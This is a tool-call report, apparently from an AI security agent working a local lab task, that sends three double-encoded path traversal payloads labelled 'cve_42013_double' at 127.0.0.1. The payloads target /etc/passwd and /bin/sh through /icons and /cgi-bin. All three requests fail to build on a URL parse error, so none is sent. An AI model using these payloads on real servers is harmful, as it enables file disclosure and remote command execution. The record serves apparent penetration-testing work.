# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: tool-call-afb0c8c72960ea2735a112b0
- **Identifier**: cve_42013_double

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 2048
max-requests: 4
method: GET
query: {}
redirect-times: 3
runtime_id: ed6833f8-1c51-4acc-b72c-a6795934157e
timeout: 10
url: http://127.0.0.1:32829{{params(path)}}
variables:
    path:
        - /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd
        - /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh
        - /icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 0,
      "duration_ms": 0,
      "filter_reason": "",
      "filtered": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_valid": true,
      "request_built": false,
      "request_completed": true,
      "request_sent": false,
      "response_received": false,
      "status_code": null,
      "transport_error": "request_build_error: parse \"http://127.0.0.1:32829/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd\": invalid URL escape \"%%3\"",
      "url": "http://127.0.0.1:32829/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
    },
    {
      "artifact_error": null,
      "body_size": 0,
      "duration_ms": 0,
      "filter_reason": "",
      "filtered": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_valid": true,
      "request_built": false,
      "request_completed": true,
      "request_sent": false,
      "response_received": false,
      "status_code": null,
      "transport_error": "request_build_error: parse \"http://127.0.0.1:32829/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh\": invalid URL escape \"%%3\"",
      "url": "http://127.0.0.1:32829/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh"
    },
    {
      "artifact_error": null,
      "body_size": 0,
      "duration_ms": 0,
      "filter_reason": "",
      "filtered": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_valid": true,
      "request_built": false,
      "request_completed": true,
      "request_sent": false,
      "response_received": false,
      "status_code": null,
      "transport_error": "request_build_error: parse \"http://127.0.0.1:32829/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd\": invalid URL escape \"%%3\"",
      "url": "http://127.0.0.1:32829/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-4238185325.txt",
  "request_completed_count": 3,
  "request_count": 3,
  "request_sent_count": 0,
  "response_received_count": 0,
  "status_code_distribution": {},
  "transport_error_count": 3
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 3 requests, concurrent=5 ===
[error] failed to parse URL to HTTP request: parse "http://127.0.0.1:32829/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd": invalid URL escape "%%3". Recovery: provide an absolute URL such as https://host/path, or use packet mode when exact request bytes are required. Request was not sent.
[error] failed to parse URL to HTTP request: parse "http://127.0.0.1:32829/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd": invalid URL escape "%%3". Recovery: provide an absolute URL such as https://host/path, or use packet mode when exact request bytes are required. Request was not sent.
[error] failed to parse URL to HTTP request: parse "http://127.0.0.1:32829/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh": invalid URL escape "%%3". Recovery: provide an absolute URL such as https://host/path, or use packet mode when exact request bytes are required. Request was not sent.
[info] [3/3] http://127.0.0.1:32829/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd -> status=<nil>, body=0 bytes, duration=0ms, keyword=0, regexp=0 (valid=true), filtered=false, error=request_build_error: parse "http://127.0.0.1:32829/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd": invalid URL escape "%%3"
[info] [1/3] http://127.0.0.1:32829/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd -> status=<nil>, body=0 bytes, duration=0ms, keyword=0, regexp=0 (valid=true), filtered=false, error=request_build_error: parse "http://127.0.0.1:32829/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd": invalid URL escape "%%3"
[info] [2/3] http://127.0.0.1:32829/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh -> status=<nil>, body=0 bytes, duration=0ms, keyword=0, regexp=0 (valid=true), filtered=false, error=request_build_error: parse "http://127.0.0.1:32829/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh": invalid URL escape "%%3"
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-4238185325.txt
[info] === Batch Request Summary ===
Total: 3, Sent: 0, Responses: 0, Filtered: 0, Transport errors: 3
Status distribution: map[]

--- Request #1 ---
URL: http://127.0.0.1:32829/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd
Path: <nil>
HTTPS: <nil>
Status: <nil>
Size: 0 bytes
Duration: 0ms
request #1 packet (preview):
<nil>
Transport error: request_build_error: parse "http://127.0.0.1:32829/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd": invalid URL escape "%%3"

--- Request #2 ---
URL: http://127.0.0.1:32829/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh
Path: <nil>
HTTPS: <nil>
Status: <nil>
Size: 0 bytes
Duration: 0ms
request #2 packet (preview):
<nil>
Transport error: request_build_error: parse "http://127.0.0.1:32829/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh": invalid URL escape "%%3"

--- Request #3 ---
URL: http://127.0.0.1:32829/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd
Path: <nil>
HTTPS: <nil>
Status: <nil>
Size: 0 bytes
Duration: 0ms
request #3 packet (preview):
<nil>
Transport error: request_build_error: parse "http://127.0.0.1:32829/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd": invalid URL escape "%%3"

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | <nil> | ERROR | 0 | 0ms | 
2 | <nil> | ERROR | 0 | 0ms | 
3 | <nil> | ERROR | 0 | 0ms | 

[info] multi-packet summary: requests=3, sent=0, responses=0, filtered=0, errors=3, status=map[]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/32_session_20261201_ed683/task_react-http12700132829can_you_find_a_-3Mq8nAbp/tool_calls/5_do_http_request_cve_42013_double/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/32_session_20261201_ed683/task_react-http12700132829can_you_find_a_-3Mq8nAbp/tool_calls/5_do_http_request_cve_42013_double/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/32_session_20261201_ed683/task_react-http12700132829can_you_find_a_-3Mq8nAbp/tool_calls/5_do_http_request_cve_42013_double/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/32_session_20261201_ed683/task_react-http12700132829can_you_find_a_-3Mq8nAbp/tool_calls/5_do_http_request_cve_42013_double/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/32_session_20261201_ed683/task_react-http12700132829can_you_find_a_-3Mq8nAbp/tool_calls/5_do_http_request_cve_42013_double/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/32_session_20261201_ed683/task_react-http12700132829can_you_find_a_-3Mq8nAbp/tool_calls/5_do_http_request_cve_42013_double/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/32_session_20261201_ed683/task_react-http12700132829can_you_find_a_-3Mq8nAbp/tool_calls/5_do_http_request_cve_42013_double/manifest.json)
